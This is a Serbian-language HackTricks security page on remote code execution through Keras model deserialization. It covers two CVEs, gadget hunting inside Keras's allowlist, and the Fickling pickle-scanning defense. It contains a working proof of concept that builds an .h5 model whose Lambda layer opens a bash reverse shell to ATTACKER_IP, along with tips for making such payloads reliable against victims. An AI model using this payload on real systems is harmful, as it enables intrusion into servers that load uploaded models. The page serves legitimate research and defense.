# <span class="translation-source-anchor" id="keras-model-deserialization-rce-and-gadget-hunting"></span>RCE pri deserijalizaciji Keras modela i potraga za gadžetima

{{#include ../banners/hacktricks-training.md}}

Ova stranica sažima praktične tehnike eksploatacije procesa deserijalizacije Keras modela, objašnjava interne detalje izvornog formata .keras i površinu napada, te pruža istraživački alat za pronalaženje ranjivosti u datotekama modela (MFV) i gadžeta nakon ispravke.

## <span class="translation-source-anchor" id="keras-model-format-internals"></span>Interni detalji formata .keras modela

Datoteka .keras je ZIP arhiva koja sadrži najmanje:<sup>[[1]](#references)</sup>
- metadata.json – opšte informacije (npr. verzija Kerasa)
- config.json – arhitektura modela (primarna površina napada)
- model.weights.h5 – težine u formatu HDF5

config.json pokreće rekurzivnu deserijalizaciju: Keras uvozi module, razrešava klase/funkcije i ponovo konstruiše slojeve/objekte iz rečnika pod kontrolom napadača.<sup>[[1]](#references)</sup>

Primer isečka za objekat Dense sloja:

```json
{
  "module": "keras.layers",
  "class_name": "Dense",
  "config": {
    "units": 64,
    "activation": {
      "module": "keras.activations",
      "class_name": "relu"
    },
    "kernel_initializer": {
      "module": "keras.initializers",
      "class_name": "GlorotUniform"
    }
  }
}
```

Deserijalizacija obavlja sledeće:<sup>[[1]](#references)</sup>
- Uvoz modula i razrešavanje simbola na osnovu ključeva module/class_name
- Poziv from_config(...) ili konstruktora sa kwargs argumentima pod kontrolom napadača
- Rekurzivna obrada ugnježdenih objekata (aktivacije, inicijalizatori, ograničenja itd.)

Istorijski gledano, ovo je napadaču koji sastavlja config.json pružalo tri mogućnosti:<sup>[[1]](#references)</sup>
- Kontrola nad tim koji se moduli uvoze
- Kontrola nad tim koje se klase/funkcije razrešavaju
- Kontrola nad kwargs argumentima koji se prosleđuju konstruktorima/from_config

## <span class="translation-source-anchor" id="cve-2024-3660--lambda-layer-bytecode-rce"></span>CVE-2024-3660 – RCE putem bajtkoda Lambda sloja

Osnovni uzrok:
- Zastarela deserijalizacija Lambda objekta rekonstruisala je Python funkciju iz maršalizovanog koda pod kontrolom napadača: `func_load()` dekodira payload iz base64 formata, poziva `marshal.loads()` i kreira `FunctionType`. Bajtkod dobijene funkcije izvršava se kada se Lambda pozove, a učitavači pogođeni ovom ranjivošću, pre verzije 2.13, nisu sprovodili provere bezbednog režima za zastarele formate.<sup>[[3]](#references)[[16]](#references)[[17]](#references)[[18]](#references)</sup>

U izvornoj Keras v3 arhivi, funkcija Lambda predstavljena je objektom `__lambda__`, čije polje `code` sadrži maršalizovani kod kodiran u base64 formatu:<sup>[[17]](#references)[[18]](#references)</sup>

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "exploit_lambda",
    "function": {
      "class_name": "__lambda__",
      "config": {
        "code": "<base64(marshal.dumps(function.__code__))>",
        "defaults": null,
        "closure": null
      }
    }
  }
}
```

Mitigation:
- Keras podrazumevano nameće `safe_mode=True` za izvorni format Keras v3. Serijalizovane Python lambda funkcije u objektu `Lambda` blokirane su, osim ako korisnik izričito ne isključi ovu zaštitu pomoću `safe_mode=False`; ova zaštita ne obuhvata zastarele formate na isti način.<sup>[[1]](#references)[[16]](#references)[[17]](#references)</sup>

Notes:
- Zastareli formati (starija HDF5 čuvanja) ili starije baze koda možda ne sprovode savremene provere, pa napadi tipa „vraćanja na stariju verziju” i dalje mogu uspeti kada žrtve koriste starije učitavače.

## <span class="translation-source-anchor" id="cve-2025-1550--arbitrary-module-import-in-keras-30038x"></span>CVE-2025-1550 – proizvoljan uvoz modula u Keras-u 3.0.0–3.8.x

Osnovni uzrok:
- `_retrieve_class_or_fn` je koristio `importlib.import_module(module)` nad nizovima modula pod kontrolom napadača iz datoteke `config.json`.
- Uticaj: Napravljena `.keras` arhiva mogla je da navede `Model.load_model()` da uveze module i funkcije koje je izabrao napadač, uz neželjena dejstva pri uvozu i argumente pod kontrolom napadača, čak i kada je `safe_mode=True`.<sup>[[1]](#references)[[4]](#references)</sup>

Ideja za iskorišćavanje:

```json
{
  "module": "maliciouspkg",
  "class_name": "Danger",
  "config": {"arg": "val"}
}
```

Bezbednosna poboljšanja (Keras ≥ 3.9):<sup>[[1]](#references)[[2]](#references)</sup>
- Lista dozvoljenih modula: uvoz je ograničen na module zvaničnog ekosistema: keras, keras_hub, keras_cv, keras_nlp
- Podrazumevani bezbedni režim: safe_mode=True blokira nebezbedno učitavanje serijalizovanih funkcija Lambda
- Osnovna provera tipova: deserializovani objekti moraju da odgovaraju očekivanim tipovima

## <span class="translation-source-anchor" id="practical-exploitation-tensorflow-keras-hdf5-h5-lambda-rce"></span>Praktično iskorišćavanje: RCE preko Lambda sloja u TensorFlow-Keras HDF5 fajlu (.h5)

Starije primene TensorFlow-Keras-a možda i dalje prihvataju HDF5 fajlove modela (`.h5`). Ako napadač može da otpremi model koji server kasnije učitava ili koristi za inferenciju, ranjivi učitavač može da deserijalizuje Lambda sloj koji sadrži Python kod pod kontrolom napadača, koji se zatim može izvršiti u okviru toka rada aplikacije sa modelom.<sup>[[3]](#references)[[7]](#references)[[16]](#references)</sup>

Minimalni PoC za pravljenje zlonamernog .h5 fajla čiji Lambda sloj pokreće obrnuti shell kada ciljna mašina pozove model:

```python
import tensorflow as tf

def exploit(x):
    import os
    os.system("bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'")
    return x

m = tf.keras.Sequential()
m.add(tf.keras.layers.Input(shape=(64,)))
m.add(tf.keras.layers.Lambda(exploit))
m.compile()
m.save("exploit.h5")  # legacy HDF5 container
```

Napomene i saveti za pouzdanost:
- Tačke pokretanja se razlikuju u zavisnosti od formata i toka rada; u opisanom slučaju, payload se izvršio dva puta tokom predviđanja. Pretpostavite da se neželjena dejstva mogu ponoviti i napravite payload-e tako da budu idempotentni.<sup>[[7]](#references)</sup>
- Zaključavanje verzija: uskladite verzije TF/Keras/Python okruženja žrtve da biste izbegli nepodudaranja pri serijalizaciji. Na primer, napravite artefakte u Python-u 3.8 sa TensorFlow-om 2.13.1 ako cilj koristi te verzije.<sup>[[7]](#references)</sup>
- Brzo preslikavanje okruženja:

```dockerfile
FROM python:3.8-slim
RUN pip install tensorflow-cpu==2.13.1
```

- Provera: bezopasan payload kao što je os.system("ping -c 1 YOUR_IP") pomaže da se potvrdi izvršavanje (npr. praćenjem ICMP saobraćaja pomoću tcpdump-a) pre prelaska na obrnuti shell.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="post-fix-gadget-surface-inside-allowlist"></span>Površina za gadgete nakon ispravke unutar liste dozvoljenih

Čak i uz Keras-ovu listu dozvoljenih modula i bezbedni režim, dozvoljeni pozivi mogu da izazovu neželjena dejstva. Na primer, `keras.utils.get_file` preuzima URL i upisuje sadržaj na podešenu lokaciju keša, zbog čega je mogući kandidat za analizu kao gadget.<sup>[[1]](#references)[[19]](#references)</sup>

Moguća Lambda konfiguracija (proverite potpis poziva u kontrolisanom testu):

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "dl",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/artifact.bin",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}
```

Važno ograničenje:
- `Lambda.call()` uvek prosleđuje ulaz modela kao prvi pozicioni argument, a podešeni `arguments` kao argumente po imenu. Za `get_file`, ta poziciona vrednost popunjava `fname`; nepodudaranje tenzora i putanje može dovesti do toga da ovaj kandidat ne uspe pre bilo kakvog preuzimanja, tako da ne predstavlja garantovano funkcionalan gadžet.<sup>[[1]](#references)[[16]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="ml-pickle-import-allowlisting-for-aiml-models-fickling"></span>Dozvoljavanje uvoza za ML pickle datoteke za AI/ML modele (Fickling)

Mnogi formati AI/ML modela (PyTorch `.pt`/`.pth`/`.ckpt`, joblib/scikit-learn artefakti i drugi izvorni Python formati) sadrže Python pickle podatke. Gorenavedena zastarela putanja Keras Lambda umesto toga koristi bajtkod funkcija u marshaled formatu, pa predstavlja zaseban rizik od deserijalizacije. Pickle opkodovi mogu da pokrenu ponašanje pod kontrolom napadača tokom deserijalizacije, uključujući neovlašćenu izmenu modela ili RCE, a jednostavni skeneri mogu da propuste nove ili nenavedene opasne uvoze.<sup>[[7]](#references)[[8]](#references)[[14]](#references)[[18]](#references)</sup>

Praktična odbrana koja podrazumevano odbija sve jeste da se zakači Python pickle deserijalizator i da se tokom raspakivanja dozvoli samo proveren skup bezopasnih uvoza povezanih sa ML-om. Fickling, koji je razvio Trail of Bits, primenjuje ovu politiku i isporučuje pažljivo sastavljenu listu dozvoljenih ML uvoza, zasnovanu na hiljadama javnih Hugging Face pickle datoteka.<sup>[[8]](#references)[[13]](#references)</sup>

Bezbednosni model za „bezbedne“ uvoze (intuicije sažete iz istraživanja i prakse): simboli koje koristi pickle datoteka moraju istovremeno da:<sup>[[8]](#references)</sup>
- Ne izvršavaju kod niti pokreću izvršavanje (bez objekata kompajliranog ili izvornog koda, pokretanja komandne linije, kuka itd.)
- Ne pribavljaju niti postavljaju proizvoljne atribute ili stavke
- Ne uvoze niti pribavljaju reference na druge Python objekte iz pickle virtuelne mašine
- Ne pokreću nikakve sekundarne deserijalizatore (npr. marshal, ugnježdeni pickle), čak ni posredno

Omogućite Fickling zaštitu što ranije pri pokretanju procesa kako bi se proverilo svako učitavanje pickle datoteka koje obavljaju okviri (torch.load, joblib.load itd.):<sup>[[9]](#references)</sup>

```python
import fickling
# Sets global hooks on the stdlib pickle module
fickling.hook.activate_safe_ml_environment()
```

Operativni saveti:
- Po potrebi možete privremeno da isključite i ponovo uključite kuke:<sup>[[9]](#references)</sup>

```python
fickling.hook.deactivate_safe_ml_environment()
# ... load fully trusted files only ...
fickling.hook.activate_safe_ml_environment()
```

- Ako je poznati ispravan model blokiran, nakon provere simbola proširite listu dozvoljenih za svoje okruženje:<sup>[[9]](#references)</sup>

```python
fickling.hook.activate_safe_ml_environment(also_allow=[
    "package.subpackage.safe_symbol",
    "another.safe.import",
])
```

- Fickling nudi i generičke zaštitne mehanizme tokom izvršavanja ako želite precizniju kontrolu:<sup>[[9]](#references)</sup>
  - fickling.always_check_safety() za obaveznu proveru svih pickle.load() poziva
  - with fickling.check_safety(): za ograničenu primenu provera
  - fickling.load(path) / fickling.is_likely_safe(path) za pojedinačne provere

- Kad god je moguće, dajte prednost formatima modela koji ne koriste pickle (npr. SafeTensors).<sup>[[15]](#references)</sup> Ako morate da prihvatate pickle datoteke, pokrećite učitavače sa najmanjim potrebnim privilegijama, bez izlaznog mrežnog saobraćaja, i primenjujte listu dozvoljenih uvoza.

Ova strategija, koja kao polazište koristi listu dozvoljenih uvoza, dokazano blokira uobičajene putanje eksploatacije ML pickle datoteka, uz visoku kompatibilnost. U ToB-ovom testiranju, Fickling je detektovao 100% sintetičkih zlonamernih datoteka i dozvolio oko 99% ispravnih datoteka iz popularnih Hugging Face repozitorijuma.<sup>[[8]](#references)[[10]](#references)</sup>


## <span class="translation-source-anchor" id="researcher-toolkit"></span>Alati za istraživače

1) Sistematsko otkrivanje gadžeta u dozvoljenim modulima

Nabrojte moguće pozive kroz keras, keras_nlp, keras_cv, keras_hub i dajte prednost onima koji mogu da izazovu sporedne efekte u vezi sa datotekama/mrežom/procesima/okruženjem.<sup>[[1]](#references)</sup>

<details>
<summary>Nabrojte potencijalno opasne pozive u dozvoljenim Keras modulima</summary>

```python
import importlib, inspect, pkgutil

ALLOWLIST = ["keras", "keras_nlp", "keras_cv", "keras_hub"]

seen = set()

def iter_modules(mod):
    if not hasattr(mod, "__path__"):
        return
    for m in pkgutil.walk_packages(mod.__path__, mod.__name__ + "."):
        yield m.name

candidates = []
for root in ALLOWLIST:
    try:
        r = importlib.import_module(root)
    except Exception:
        continue
    for name in iter_modules(r):
        if name in seen:
            continue
        seen.add(name)
        try:
            m = importlib.import_module(name)
        except Exception:
            continue
        for n, obj in inspect.getmembers(m):
            if inspect.isfunction(obj) or inspect.isclass(obj):
                sig = None
                try:
                    sig = str(inspect.signature(obj))
                except Exception:
                    pass
                doc = (inspect.getdoc(obj) or "").lower()
                text = f"{name}.{n} {sig} :: {doc}"
                # Heuristics: look for I/O or network-ish hints
                if any(x in doc for x in ["download", "file", "path", "open", "url", "http", "socket", "env", "process", "spawn", "exec"]):
                    candidates.append(text)

print("\n".join(sorted(candidates)[:200]))
```

</details>

2) Direktno testiranje deserijalizacije (nije potrebna .keras arhiva)

Prosledite posebno pripremljene rečnike direktno Keras deserijalizatorima da biste utvrdili koje parametre prihvataju i pratili sporedne efekte.<sup>[[1]](#references)</sup>

```python
import keras

cfg = {
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "probe",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/x",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}

layer = keras.saving.deserialize_keras_object(cfg, safe_mode=True)  # Observe behavior
```

3) Ispitivanje različitih verzija i formata

Keras postoji u više kodnih baza/generacija sa različitim zaštitnim merama i formatima:<sup>[[1]](#references)</sup>
- Ugrađeni Keras u TensorFlow-u: tensorflow/python/keras (zastareo, predviđen za uklanjanje)
- tf-keras: održava se zasebno
- Keras 3 sa podrškom za više pozadinskih okruženja (zvanični): uveden je izvorni format .keras

Ponovite testove u različitim kodnim bazama i formatima (.keras naspram starog HDF5) da biste otkrili regresije ili nedostajuće zaštitne mere.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Otkrivanje ranjivosti u deserijalizaciji Keras modela (huntr blog)](https://blog.huntr.com/hunting-vulnerabilities-in-keras-model-deserialization)
- [2] [Keras PR #20751 – Dodate provere serijalizacije](https://github.com/keras-team/keras/pull/20751)
- [3] [CVE-2024-3660 – RCE pri deserijalizaciji Keras Lambda funkcije](https://nvd.nist.gov/vuln/detail/CVE-2024-3660)
- [4] [CVE-2025-1550 – Uvoz proizvoljnih modula u Keras-u (≤ 3.8)](https://nvd.nist.gov/vuln/detail/CVE-2025-1550)
- [5] [huntr izveštaj – proizvoljan uvoz #1](https://huntr.com/bounties/135d5dcd-f05f-439f-8d8f-b21fdf171f3e)
- [6] [huntr izveštaj – proizvoljan uvoz #2](https://huntr.com/bounties/6fcca09c-8c98-4bc5-b32c-e883ab3e4ae3)
- [7] [HTB Artificial – RCE preko TensorFlow .h5 Lambda funkcije do root pristupa](https://0xdf.gitlab.io/2025/10/25/htb-artificial.html)
- [8] [Blog Trail of Bits – novi skener pickle datoteka za AI/ML, Fickling](https://blog.trailofbits.com/2025/09/16/ficklings-new-ai/ml-pickle-file-scanner/)
- [9] [Fickling – Zaštita AI/ML okruženja (README)](https://github.com/trailofbits/fickling#securing-aiml-environments)
- [10] [Korpus za testiranje skeniranja pickle datoteka u Fickling-u](https://github.com/trailofbits/fickling/tree/master/pickle_scanning_benchmark)
- [11] [Picklescan](https://github.com/mmaitre314/picklescan)
- [12] [ModelScan](https://github.com/protectai/modelscan)
- [13] [model-unpickler](https://github.com/goeckslab/model-unpickler)
- [14] [Pozadina napada Sleepy Pickle](https://blog.trailofbits.com/2024/06/11/exploiting-ml-models-with-pickle-file-attacks-part-1/)
- [15] [Projekat SafeTensors](https://github.com/safetensors/safetensors)
- [16] [CERT/CC VU#253266 – Keras Lambda slojevi omogućavaju ubacivanje proizvoljnog koda](https://kb.cert.org/vuls/id/253266)
- [17] [Izvorni kod Keras Lambda sloja (v3.10.0)](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/layers/core/lambda_layer.py)
- [18] [Izvorni kod Keras Python pomoćnih funkcija (v3.10.0)](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/utils/python_utils.py)
- [19] [Keras API `get_file`](https://keras.io/api/utils/python_utils/#get_file-function)

{{#include ../banners/hacktricks-training.md}}
